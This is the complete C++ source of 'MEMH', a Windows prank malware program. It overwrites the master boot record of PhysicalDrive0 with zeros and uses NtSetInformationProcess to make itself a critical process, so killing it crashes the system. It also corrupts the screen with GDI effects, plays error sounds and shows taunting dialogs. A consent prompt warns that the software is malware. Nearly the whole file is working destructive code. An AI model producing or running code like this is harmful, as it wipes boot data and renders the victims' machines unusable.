#include <Windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "Shell32.lib")

// false = do not open any websites.
// true  = open all websites once.
static const bool OPEN_WEBSITES_ONCE = false;

BOOL EnablePriv(LPCSTR lpszPriv)
{
	HANDLE hToken = NULL;
	LUID luid;
	TOKEN_PRIVILEGES tkprivs;

	ZeroMemory(&tkprivs, sizeof(tkprivs));

	if (!OpenProcessToken(
		GetCurrentProcess(),
		TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
		&hToken))
	{
		return FALSE;
	}

	if (!LookupPrivilegeValueA(NULL, lpszPriv, &luid))
	{
		CloseHandle(hToken);
		return FALSE;
	}

	tkprivs.PrivilegeCount = 1;
	tkprivs.Privileges[0].Luid = luid;
	tkprivs.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	SetLastError(ERROR_SUCCESS);

	BOOL result = AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tkprivs,
		sizeof(tkprivs),
		NULL,
		NULL
	);

	DWORD adjustError = GetLastError();

	CloseHandle(hToken);

	// AdjustTokenPrivileges can return TRUE even when
	// the privilege was not successfully assigned.
	return result && adjustError != ERROR_NOT_ALL_ASSIGNED;
}

BOOL ProtectProcess()
{
	typedef LONG (NTAPI *NtSetInformationProcessPtr)(
		HANDLE ProcessHandle,
		ULONG ProcessInformationClass,
		PVOID ProcessInformation,
		ULONG ProcessInformationLength
	);

	// SeDebugPrivilege is usually needed to mark the process critical.
	if (!EnablePriv(SE_DEBUG_NAME))
	{
		return FALSE;
	}

	HMODULE ntdll = GetModuleHandleA("ntdll.dll");

	if (ntdll == NULL)
	{
		ntdll = LoadLibraryA("ntdll.dll");
	}

	if (ntdll == NULL)
	{
		return FALSE;
	}

	NtSetInformationProcessPtr pNtSetInformationProcess =
		(NtSetInformationProcessPtr)GetProcAddress(
			ntdll,
			"NtSetInformationProcess"
		);

	if (pNtSetInformationProcess == NULL)
	{
		return FALSE;
	}

	ULONG isCritical = 1;

	// ProcessBreakOnTermination = 29.
	LONG status = pNtSetInformationProcess(
		GetCurrentProcess(),
		29,
		&isCritical,
		sizeof(isCritical)
	);

	// A negative NTSTATUS value indicates failure.
	return status >= 0;
}

void OpenNotepadWithMessage()
{
	char tempPath[MAX_PATH] = { 0 };
	char filePath[MAX_PATH] = { 0 };
	char parameters[MAX_PATH + 3] = { 0 };

	DWORD pathLength = GetTempPathA(MAX_PATH, tempPath);

	if (pathLength == 0 || pathLength > MAX_PATH)
	{
		ShellExecuteA(
			NULL,
			"open",
			"notepad.exe",
			NULL,
			NULL,
			SW_SHOW
		);

		return;
	}

	if (GetTempFileNameA(tempPath, "mem", 0, filePath) == 0)
	{
		ShellExecuteA(
			NULL,
			"open",
			"notepad.exe",
			NULL,
			NULL,
			SW_SHOW
		);

		return;
	}

	HANDLE file = CreateFileA(
		filePath,
		GENERIC_WRITE,
		0,
		NULL,
		CREATE_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);

	if (file != INVALID_HANDLE_VALUE)
	{
		const char text[] = "HA-HA!";
		DWORD written = 0;

		WriteFile(
			file,
			text,
			(DWORD)(sizeof(text) - 1),
			&written,
			NULL
		);

		CloseHandle(file);
	}

	wsprintfA(parameters, "\"%s\"", filePath);

	ShellExecuteA(
		NULL,
		"open",
		"notepad.exe",
		parameters,
		NULL,
		SW_SHOW
	);
}

void OpenWebsite(LPCSTR address)
{
	ShellExecuteA(
		NULL,
		"open",
		address,
		NULL,
		NULL,
		SW_SHOWNORMAL
	);
}

void OpenWebsitesOnce()
{
	static bool websitesAlreadyOpened = false;

	if (websitesAlreadyOpened)
	{
		return;
	}

	websitesAlreadyOpened = true;

	static const char* websites[] =
	{
		"https://www.google.com/search?q=rick+astley+is+everywhere",
		"https://www.google.com/search?q=is+rickroll+the+best+meme+ever",
		"https://www.google.com/search?q=harambe+meme+2016",
		"https://www.google.com/search?q=damn+daniel+meme",
		"https://www.google.com/search?q=dat+boi+meme",
		"https://www.google.com/search?q=pokemon+go+memes+2016",
		"https://www.google.com/search?q=PPAP+pen+pineapple+apple+pen",
		"https://www.google.com/search?q=confused+mr+krabs+meme",
		"https://www.google.com/search?q=spongebob+caveman+meme",
		"https://www.google.com/search?q=MLG+memes+2016",
		"https://www.google.com/search?q=nyan+cat+meme",
		"https://www.google.com/search?q=we+are+number+one+meme",
		"https://www.google.com/search?q=top+10+memes+of+2016"
	};

	const int websiteCount =
		(int)(sizeof(websites) / sizeof(websites[0]));

	for (int i = 0; i < websiteCount; i++)
	{
		OpenWebsite(websites[i]);

		// Small delay between tabs. This loop runs only once.
		Sleep(350);
	}
}

DWORD WINAPI errorsounds(LPVOID lpstart)
{
	static const UINT sounds[] =
	{
		MB_ICONERROR,
		MB_ICONWARNING,
		MB_ICONASTERISK,
		MB_ICONQUESTION
	};

	const int soundCount =
		(int)(sizeof(sounds) / sizeof(sounds[0]));

	while (true)
	{
		MessageBeep(sounds[rand() % soundCount]);

		Sleep(350 + (rand() % 600));
	}

	return 0;
}

// Runs once and overwrites the first 512 bytes of PhysicalDrive0.
DWORD WINAPI mbr(LPVOID lpstart)
{
	char mbrData[512];

	ZeroMemory(&mbrData, sizeof(mbrData));

	HANDLE drive = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		0,
		NULL
	);

	if (drive != INVALID_HANDLE_VALUE)
	{
		DWORD written = 0;

		WriteFile(
			drive,
			mbrData,
			512,
			&written,
			NULL
		);

		FlushFileBuffers(drive);
		CloseHandle(drive);
	}

	return 0;
}

DWORD WINAPI message(LPVOID lpstart)
{
	while (true)
	{
		MessageBoxW(
			NULL,
			L"HA-HA! YOUR PC IS DOOMED BY MEMH!",
			L"Nelson Muntz",
			MB_SYSTEMMODAL | MB_OK | MB_ICONWARNING
		);

		Sleep(10000);
	}

	return 0;
}

DWORD WINAPI colours(LPVOID lpstart)
{
	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		HWND foregroundWindow = GetForegroundWindow();
		HDC foregroundDC = GetDC(foregroundWindow);
		HDC desktopDC = GetDC(NULL);

		if (foregroundDC != NULL && desktopDC != NULL)
		{
			BitBlt(
				desktopDC,
				-1,
				1,
				screenWidth,
				screenHeight,
				foregroundDC,
				2,
				2,
				0x999999
			);
		}

		if (foregroundDC != NULL)
		{
			ReleaseDC(foregroundWindow, foregroundDC);
		}

		if (desktopDC != NULL)
		{
			ReleaseDC(NULL, desktopDC);
		}

		Sleep(500);
	}

	return 0;
}

DWORD WINAPI glitches(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (
			hdc != NULL &&
			screenWidth > 400 &&
			screenHeight > 400)
		{
			int x1 = rand() % (screenWidth - 400);
			int y1 = rand() % (screenHeight - 400);
			int x2 = rand() % (screenWidth - 400);
			int y2 = rand() % (screenHeight - 400);
			int width = rand() % 400;
			int height = rand() % 400;

			BitBlt(
				hdc,
				x1,
				y1,
				width,
				height,
				hdc,
				x2,
				y2,
				SRCCOPY
			);
		}

		Sleep(150);
	}

	return 0;
}

DWORD WINAPI tunnel(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);
	HWND desktopWindow = GetDesktopWindow();
	RECT rect;

	while (true)
	{
		if (
			hdc != NULL &&
			GetWindowRect(desktopWindow, &rect))
		{
			int width = rect.right - rect.left;
			int height = rect.bottom - rect.top;

			if (width > 50 && height > 50)
			{
				StretchBlt(
					hdc,
					25,
					25,
					width - 50,
					height - 50,
					hdc,
					0,
					0,
					width,
					height,
					SRCCOPY
				);
			}
		}

		Sleep(100);
	}

	return 0;
}

DWORD WINAPI invers(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (hdc != NULL)
		{
			BitBlt(
				hdc,
				0,
				0,
				screenWidth,
				screenHeight,
				hdc,
				0,
				0,
				NOTSRCCOPY
			);
		}

		Sleep(2000);
	}

	return 0;
}

DWORD WINAPI drawwarning(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (
			hdc != NULL &&
			screenWidth > 0 &&
			screenHeight > 0)
		{
			DrawIcon(
				hdc,
				rand() % screenWidth,
				rand() % screenHeight,
				LoadIcon(NULL, IDI_WARNING)
			);
		}

		Sleep(100);
	}

	return 0;
}

DWORD WINAPI drawerror(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);
	POINT cursorPosition;

	while (true)
	{
		if (
			hdc != NULL &&
			GetCursorPos(&cursorPosition))
		{
			DrawIcon(
				hdc,
				cursorPosition.x,
				cursorPosition.y,
				LoadIcon(NULL, IDI_HAND)
			);
		}

		Sleep(10);
	}

	return 0;
}

int WINAPI WinMain(
	HINSTANCE hInstance,
	HINSTANCE hPrevInstance,
	LPSTR lpCmdLine,
	int nCmdShow)
{
	srand((unsigned int)GetTickCount());

	// Prevent multiple copies from repeatedly opening websites
	// and repeatedly writing to the MBR.
	HANDLE singleInstance = CreateMutexA(
		NULL,
		TRUE,
		"MEMH_Single_Instance_Mutex"
	);

	if (singleInstance == NULL)
	{
		MessageBoxA(
			NULL,
			"Could not create the single-instance mutex.",
			"MEMH",
			MB_OK | MB_ICONERROR
		);

		return 1;
	}

	if (GetLastError() == ERROR_ALREADY_EXISTS)
	{
		MessageBoxA(
			NULL,
			"MEMH is already running.\n\n"
			"No additional websites or MBR writes were started.",
			"MEMH",
			MB_OK | MB_ICONINFORMATION
		);

		CloseHandle(singleInstance);
		return 0;
	}

	int answer = MessageBoxA(
		NULL,
		"The software you just executed is considered malware.\n\n"
		"It opens Notepad and displays visual and sound effects.\n"
		"It overwrites the MBR on PhysicalDrive0.\n\n"
		"Ending its task after protection is enabled may crash Windows.\n\n"
		"Back up your data and test it in a virtual machine.\n\n"
		"Do you want to continue?",
		"Warning!",
		MB_YESNO | MB_ICONWARNING
	);

	if (answer == IDYES)
	{
		// Enable protection immediately, before the intro delay.
		if (!ProtectProcess())
		{
			MessageBoxA(
				NULL,
				"Critical-process protection could not be enabled.\n\n"
				"Close MEMH, then right-click MEMH.exe and select "
				"\"Run as administrator\".\n\n"
				"The payloads have not started yet.",
				"MEMH Protection Error",
				MB_OK | MB_ICONERROR
			);

			CloseHandle(singleInstance);
			return 1;
		}

		DWORD introStart = GetTickCount();

		OpenNotepadWithMessage();

		if (OPEN_WEBSITES_ONCE)
		{
			OpenWebsitesOnce();
		}

		// Main payloads start approximately 20 seconds
		// after the intro began.
		DWORD elapsed = GetTickCount() - introStart;

		if (elapsed < 20000)
		{
			Sleep(20000 - elapsed);
		}

		CreateThread(
			NULL,
			0,
			errorsounds,
			NULL,
			0,
			NULL
		);

		// The MBR thread is started only once.
		CreateThread(
			NULL,
			0,
			mbr,
			NULL,
			0,
			NULL
		);

		Sleep(30000);

		CreateThread(
			NULL,
			0,
			drawerror,
			NULL,
			0,
			NULL
		);

		Sleep(30000);

		CreateThread(
			NULL,
			0,
			message,
			NULL,
			0,
			NULL
		);

		CreateThread(
			NULL,
			0,
			drawwarning,
			NULL,
			0,
			NULL
		);

		Sleep(30000);

		CreateThread(
			NULL,
			0,
			invers,
			NULL,
			0,
			NULL
		);

		Sleep(40000);

		CreateThread(
			NULL,
			0,
			tunnel,
			NULL,
			0,
			NULL
		);

		Sleep(50000);

		CreateThread(
			NULL,
			0,
			glitches,
			NULL,
			0,
			NULL
		);

		CreateThread(
			NULL,
			0,
			colours,
			NULL,
			0,
			NULL
		);

		// Keep MEMH.exe running in Task Manager.
		Sleep(INFINITE);
	}
	else
	{
		MessageBoxA(
			NULL,
			"OK!",
			"MEMH",
			MB_OK
		);
	}

	CloseHandle(singleInstance);
	return 0;
}
